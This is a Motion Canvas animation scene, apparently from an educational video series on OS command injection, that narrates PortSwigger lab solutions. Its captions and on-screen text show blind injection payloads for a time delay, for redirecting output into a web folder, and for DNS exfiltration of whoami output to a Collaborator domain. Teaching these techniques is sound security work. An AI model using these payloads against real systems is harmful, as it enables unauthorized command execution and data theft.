// Scene 03 — blind execution: timing, output redirection, out-of-band DNS,
// and the out-of-band exfiltration lab walkthrough.
import { Line, Node, Rect, Txt, makeScene2D } from "@motion-canvas/2d";
import {
  all,
  createRef,
  createSignal,
  easeInOutCubic,
  easeOutBack,
  easeOutCubic,
  type ThreadGenerator,
} from "@motion-canvas/core";
import {
  Backdrop,
  C,
  CaptionRail,
  Chip,
  MONO,
  ShellPipeline,
  ShotRunner,
  Snippet,
  Stamp,
  pacer,
  typeText,
} from "../components";

const D: Record<string, number> = { "7": 57.06666666666667, "8": 47.733333333333334, "9": 67.8 };

const CAPS: Record<string, string> = {
  "7": "Most real endpoints never echo command output. Take a feedback mailer: succeed or fail, the page returns the exact same Thank you message. That is blind OS command injection, spanning four of PortSwigger's five labs. Without echoed output, three channels confirm execution. First, time delays: inject ||, ping -c 10 127.0.0.1, ||. Ten loopback packets fire one second apart, delaying the HTTP response by nearly ten seconds. Second, output redirection: use > to write whoami into a web-served folder like /var/www/images, then read that file back through the site's image endpoint.",
  "8": "What if commands run asynchronously on a background worker so response timing stays flat, and no public folder is writable? Use out-of-band detection, or OAST, as in PortSwigger's Blind OS command injection with out-of-band interaction lab. Firewalls routinely block outbound web requests on ports 80 and 443, yet servers still resolve hostnames through internal DNS resolvers. Burp Collaborator acts as the authoritative DNS nameserver for a unique domain it assigns you. Run nslookup against that domain, and recursive DNS forwards the lookup straight to your Collaborator log, carrying any prepended subdomain secret along with it.",
  "9": "Let's walk through PortSwigger's fifth lab, Blind OS command injection with out-of-band data exfiltration. Submit the feedback form and send POST /feedback/submit to Burp Repeater. Every test returns an empty status 200, with zero echoed output. Step one, replace email with x, ||, nslookup, plus, your Collaborator domain, ||. Poll Collaborator: a DNS lookup lands, proving blind execution. Step two, prepend $(whoami). before your Collaborator domain and send it again. Poll Collaborator: the server now resolves peter-8x4q.your-Collaborator-domain. Copy that username into Submit solution, and the lab is solved.",
};

export default makeScene2D(function* (view) {
  const clock = createSignal(0);
  const cap = new CaptionRail();
  const stage = createRef<Node>();

  view.add(
    <>
      <Backdrop tag="Blind channels" index="03" series="OS COMMAND INJECTION EXPLAINED" />
      <Node ref={stage} />
      {cap}
    </>,
  );

  const shots = new ShotRunner(cap, clock, D, CAPS);
  const shot = (id: string, body: ThreadGenerator, world?: Node) => shots.run(id, body, world);
  const resetCamera = () => {
    stage().position([0, 0]);
    stage().scale(1);
    stage().rotation(0);
  };

  // ===================== shot 7: blind — timing + redirection =============
  const w7 = createRef<Node>();
  const pipe7 = createRef<ShellPipeline>();
  const timer7 = createRef<Node>();
  const bar7 = createRef<Rect>();
  const barTxt7 = createRef<Txt>();
  const redir7 = createRef<Node>();
  const fetch7 = createRef<Node>();

  stage().add(
    <Node ref={w7} opacity={0}>
      <ShellPipeline ref={pipe7} y={-318} />
      <Node ref={timer7} x={-450} y={-60} opacity={0}>
        <Rect width={800} height={250} fill={C.panel} stroke={C.amber} lineWidth={2.5}>
          <Txt text="LAB 2 · TIME DELAY" fill={C.amber} fontFamily={MONO} fontSize={17} letterSpacing={2} x={-370} offsetX={-1} y={-96} />
          <Txt text="email=x||ping -c 10 127.0.0.1||" fill={C.ink} fontFamily={MONO} fontSize={18} x={-370} offsetX={-1} y={-56} />
          <Rect ref={bar7} width={40} height={26} x={-370} y={14} fill={C.coral} />
          <Txt ref={barTxt7} text="0.06 s" x={-370} offsetX={-1} y={62} fill={C.muted} fontFamily={MONO} fontSize={20} />
          <Txt text="ten packets, one second apart" fill={C.dim} fontFamily={MONO} fontSize={16} x={30} y={14} />
        </Rect>
      </Node>
      <Node ref={redir7} x={450} y={-60} opacity={0}>
        <Rect width={800} height={250} fill={C.panel} stroke={C.coral} lineWidth={2.5}>
          <Txt text="LAB 3 · OUTPUT REDIRECTION" fill={C.coral} fontFamily={MONO} fontSize={17} letterSpacing={2} x={-370} offsetX={-1} y={-96} />
          <Txt text="email=x||whoami>/var/www/images/out.txt||" fill={C.ink} fontFamily={MONO} fontSize={17} x={-370} offsetX={-1} y={-56} />
          <Txt text="GET /image?filename=out.txt" fill={C.mintSoft} fontFamily={MONO} fontSize={18} x={-370} offsetX={-1} y={-6} />
          <Txt text="→  peter-wiener" fill={C.coral} fontFamily={MONO} fontSize={22} fontWeight={800} x={-370} offsetX={-1} y={44} />
          <Txt text="the site serves its own folder" fill={C.dim} fontFamily={MONO} fontSize={16} x={-370} offsetX={-1} y={92} />
        </Rect>
      </Node>
      <Node ref={fetch7} y={236} opacity={0}>
        <Chip text="no echo on the page  ·  prove execution through the clock or the disk" color={C.shell} size={20} />
      </Node>
    </Node>,
  );

  yield* shot(
    "7",
    (function* (): ThreadGenerator {
      const p = pacer(clock, D["7"]);
      const pipe = pipe7();
      resetCamera();
      yield* w7().opacity(1, 0.45, easeOutCubic);
      yield* p.at(0.03);
      yield* pipe.build(0.26);
      yield* p.at(0.2);
      yield* pipe.highlight(4, C.coral, 0.4);
      yield* p.at(0.26);
      yield* timer7().opacity(1, 0.42, easeOutCubic);
      yield* p.at(0.34);
      yield* all(bar7().width(560, 1.5, easeOutCubic), barTxt7().text("9.1 s", 0), barTxt7().fill(C.coral, 0.2));
      yield* p.at(0.62);
      yield* redir7().opacity(1, 0.42, easeOutCubic);
      yield* p.at(0.84);
      yield* fetch7().opacity(1, 0.4, easeOutCubic);
      yield* p.end();
    })(),
    w7(),
  );

  // ===================== shot 8: OOB DNS ==================================
  const w8 = createRef<Node>();
  const wall8 = createRef<Node>();
  const dns8 = createRef<Line>();
  const collab8 = createRef<Node>();
  const log8 = createRef<Txt>();
  const http8 = createRef<Node>();

  stage().add(
    <Node ref={w8} opacity={0}>
      <Node ref={http8} x={-520} y={-190} opacity={0}>
        <Snippet
          w={520}
          h={110}
          title="TARGET SERVER"
          accent={C.obj}
          lines={[{ t: "os.system(cmd)", c: C.mintSoft }]}
        />
      </Node>
      <Line
        ref={dns8}
        points={[[-230, -190], [-40, -190], [80, -40], [300, -40]]}
        stroke={C.coral}
        lineWidth={3}
        endArrow
        arrowSize={14}
        end={0}
      />
      <Node ref={wall8} x={-10} y={-260} opacity={0}>
        <Rect width={150} height={190} fill={C.canvas} stroke={C.coral} lineWidth={3}>
          <Txt text="FIREWALL" fill={C.coral} fontFamily={MONO} fontSize={15} letterSpacing={2} y={-56} />
          <Txt text="80 / 443" fill={C.muted} fontFamily={MONO} fontSize={16} y={-18} />
          <Txt text="BLOCKED" fill={C.coral} fontFamily={MONO} fontSize={15} y={18} />
          <Txt text="53 open" fill={C.mint} fontFamily={MONO} fontSize={15} y={54} />
        </Rect>
      </Node>
      <Node ref={collab8} x={300} y={60} opacity={0}>
        <Rect width={620} height={190} fill={C.panel} stroke={C.amber} lineWidth={2.5}>
          <Txt text="BURP COLLABORATOR · AUTHORITATIVE DNS" fill={C.amber} fontFamily={MONO} fontSize={16} letterSpacing={1} y={-70} />
          <Txt
            ref={log8}
            text=""
            x={-290}
            offsetX={-1}
            y={-6}
            width={580}
            textAlign="left"
            fill={C.mintSoft}
            fontFamily={MONO}
            fontSize={18}
          />
        </Rect>
      </Node>
      <Node y={-40} x={-520}>
        <Txt text="DNS 53  →  recursive resolver  →  *.oastify.com" fill={C.muted} fontFamily={MONO} fontSize={18} />
      </Node>
    </Node>,
  );

  yield* shot(
    "8",
    (function* (): ThreadGenerator {
      const p = pacer(clock, D["8"]);
      resetCamera();
      yield* w8().opacity(1, 0.45, easeOutCubic);
      yield* p.at(0.05);
      yield* http8().opacity(1, 0.4, easeOutCubic);
      yield* p.at(0.18);
      yield* wall8().opacity(1, 0.4, easeOutCubic);
      yield* p.at(0.32);
      yield* dns8().end(1, 0.8, easeInOutCubic);
      yield* p.at(0.48);
      yield* collab8().opacity(1, 0.42, easeOutCubic);
      yield* p.at(0.56);
      log8().text("");
      yield* typeText(log8(), "Query:  k9m2.oastify.com\nQuery:  peter-8x4q.k9m2.oastify.com", 40);
      yield* p.at(0.76);
      yield* all(collab8().scale(1.03, 0.4, easeOutCubic).to(1, 0.3));
      yield* p.at(0.86);
      yield* all(stage().position([-140, -40], 0.8, easeInOutCubic), stage().scale(1.22, 0.8, easeInOutCubic));
      yield* p.end();
    })(),
    w8(),
  );

  // ===================== shot 9: the exfiltration walkthrough ============
  const w9 = createRef<Node>();
  const req9 = [createRef<Node>(), createRef<Node>(), createRef<Node>()];
  const log9 = [createRef<Node>(), createRef<Node>(), createRef<Node>()];
  const solved9 = createRef<Node>();

  stage().add(
    <Node ref={w9} opacity={0}>
      {[
        "POST /feedback/submit   name=x & email=x",
        "email=x||nslookup k9m2.oastify.com||",
        "email=x||nslookup $(whoami).k9m2.oastify.com||",
      ].map((t, i) => (
        <Node ref={req9[i]} x={-420} y={-186 + i * 112} opacity={0}>
          <Snippet w={900} h={96} accent={i === 2 ? C.coral : C.rule} lines={[{ t, c: i === 2 ? C.coral : C.mintSoft }]} />
        </Node>
      ))}
      {[
        ["200 {} — no output", C.muted],
        ["DNS A query logged", C.mint],
        ["peter-8x4q.your-domain", C.coral],
      ].map(([t, color], i) => (
        <Node ref={log9[i]} x={520} y={-186 + i * 112} opacity={0}>
          <Rect width={620} height={96} fill={C.panel} stroke={color as string} lineWidth={2}>
            <Txt text={t as string} fill={color as string} fontFamily={MONO} fontSize={20} fontWeight={700} />
          </Rect>
        </Node>
      ))}
      <Node ref={solved9} y={236} opacity={0}>
        <Stamp text="LAB SOLVED" color={C.mint} size={28} rotate={-6} />
      </Node>
    </Node>,
  );

  yield* shot(
    "9",
    (function* (): ThreadGenerator {
      const p = pacer(clock, D["9"]);
      resetCamera();
      yield* w9().opacity(1, 0.45, easeOutCubic);
      for (let i = 0; i < 3; i++) {
        yield* p.at(0.05 + i * 0.26);
        yield* all(req9[i]().opacity(1, 0.32, easeOutCubic), req9[i]().position.x(-420, 0.36, easeOutBack));
        yield* p.at(0.1 + i * 0.26);
        yield* all(log9[i]().opacity(1, 0.32, easeOutCubic), log9[i]().position.x(520, 0.36, easeOutBack));
      }
      yield* p.at(0.88);
      yield* all(solved9().opacity(1, 0.32, easeOutBack), solved9().scale(1.12, 0.25, easeOutBack));
      yield* solved9().scale(1, 0.2, easeOutCubic);
      yield* p.end();
    })(),
    w9(),
  );
});
